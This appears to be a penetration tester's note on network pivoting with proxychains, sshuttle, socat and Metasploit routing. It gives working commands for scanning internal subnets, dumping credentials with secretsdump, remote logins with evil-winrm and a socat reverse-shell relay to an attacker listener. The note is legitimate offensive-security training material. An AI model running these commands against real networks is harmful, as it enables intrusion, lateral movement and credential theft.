# Proxychains · Sshuttle · Socat — The Proxy Layer
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ PIVOT_HUB]]  ·  [[🔄 00_PIVOT_WORKFLOW]]

> [!TLDR]
> **WHEN:** You have a SOCKS proxy (from SSH `-D`, Chisel, Metasploit) and need your tools to *use* it — or you want a VPN-like route (sshuttle) or a dumb TCP relay (socat).
> **FLOW:** OPEN SOCKS → CONFIGURE proxychains → run tools prefixed → (or) sshuttle for transparent routing
> **PRIMARY CHECKS:** proxy port confirmed → `proxychains4` conf points at it → `-sT -Pn` for nmap
> **GOAL:** Drive scanners, clients and exploits through a pivot without per-tool proxy flags.

---

## 🎯 OBJECTIVE
Glue layer for pivoting: make non-proxy-aware tools traverse a SOCKS proxy (proxychains), route whole subnets transparently (sshuttle), or relay a single TCP port with no SSH at all (socat).

---

# 🧦 01 — PROXYCHAINS
> [!CHECK] You need a live SOCKS proxy first
> From [[🔐 02_SSH_Tunneling]] (`ssh -D 1080`), [[🧅 04_Chisel]] (`R:socks`), or Metasploit (`auxiliary/server/socks_proxy`).

```bash
# /etc/proxychains4.conf  →  bottom [ProxyList]:
# socks5  127.0.0.1  1080
#
# Prefer 'strict_chain'; for speed on big scans 'quiet_mode' + raise the timeouts.
```

> [!example] Scenario — scan & reach internal hosts
```bash
proxychains4 nmap -sT -Pn -n -p 21,22,80,139,445,3389 192.168.10.0/24
proxychains4 xfreerdp /v:192.168.10.5 /u:admin /p:'Pass123'
proxychains4 impacket-secretsdump DOMAIN/user:Pass@192.168.10.10
proxychains4 evil-winrm -i 192.168.10.7 -u admin -p 'Pass123'
```

> [!WARNING] The rules that trip everyone up
> - **nmap:** `-sT` (connect) **+** `-Pn` (no ping) **+** `-n` (no DNS). SYN/UDP/ICMP **cannot** cross SOCKS.
> - **No ICMP** → "host seems down" is a lie through a proxy. Scan specific TCP ports instead.
> - Tools that fork raw sockets (some scanners, ping) silently bypass or fail — proxychains only hooks `connect()`.

---

# 🌐 02 — SSHUTTLE  ·  *poor-man's VPN over SSH*
> [!example] Scenario
> You have SSH to a pivot and want a **whole subnet** routed transparently — no proxychains prefix, no per-tool config, even DNS.

> [!CHECK] Before you run it
> - SSH creds/key to the pivot. ✅
> - **Root on Kali** (sshuttle edits local routing). ✅
> - Python present on the pivot (sshuttle ships a small payload over). ✅

```bash
sudo apt install sshuttle
# Route the internal subnet through the pivot
sshuttle -r ignite@192.168.1.104 192.168.226.0/24
# Multiple subnets + DNS through the tunnel + verbose
sudo sshuttle -vr ignite@192.168.1.104 192.168.10.0/24 192.168.226.0/24 --dns
```

> [!WARNING] Limits
> - TCP (and DNS with `--dns`) only — **no ICMP/UDP**, so `ping` still won't cross.
> - Needs a real shell + Python on the pivot; won't work from a restricted/webshell foothold.

---

# 🔌 03 — SOCAT  ·  *dumb TCP relay (no SSH)*
> [!example] Scenario
> The pivot can reach an internal service and you just want to bounce one port through it — no SSH, no SOCKS.

```bash
# On the pivot: listen on 1234, forward every connection to internal 10.10.10.5:80
socat TCP-LISTEN:1234,fork,reuseaddr TCP:10.10.10.5:80 &
# From Kali: hit the pivot's 1234 → lands on the internal web app
curl http://<pivot_ip>:1234
```

> [!forge] Socat reverse-shell relay (chain a catcher)
> ```bash
> # Pivot relays an inbound shell to your Kali listener
> socat TCP-LISTEN:4444,fork TCP:192.168.1.2:4445 &
> # Kali
> nc -lvnp 4445
> ```

> [!DANGER] `fork` + `reuseaddr` stays open
> A forking relay accepts unlimited connections and survives the first client. Track the PID and `kill` it at teardown — an open relay into an internal net is exactly what blue team hunts for.

---

# 🧰 04 — METASPLOIT ROUTING (bonus)
> [!WHEN] Your foothold is a Meterpreter session
```text
# One port through the session
meterpreter> portfwd add -l 8081 -p 8080 -r 127.0.0.1
# Whole subnet + SOCKS for external tools
use post/multi/manage/autoroute    ; set session 1 ; run
use auxiliary/server/socks_proxy   ; set SRVHOST 127.0.0.1 ; set VERSION 5 ; run
# then proxychains4 <tool> as above
```

---

## 🔗 Related
- Source proxies → [[🔐 02_SSH_Tunneling]] · [[🧅 04_Chisel]] · [[🦎 03_Ligolo-NG]]
- 📋 Which one when → [[📋 06_Port-Forwarding-Cheatsheet]]
- Existing tool notes → [[Ligolo-NG============COMMANDS]] · [[Socat]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ PIVOT_HUB]] · [[🔄 00_PIVOT_WORKFLOW]]
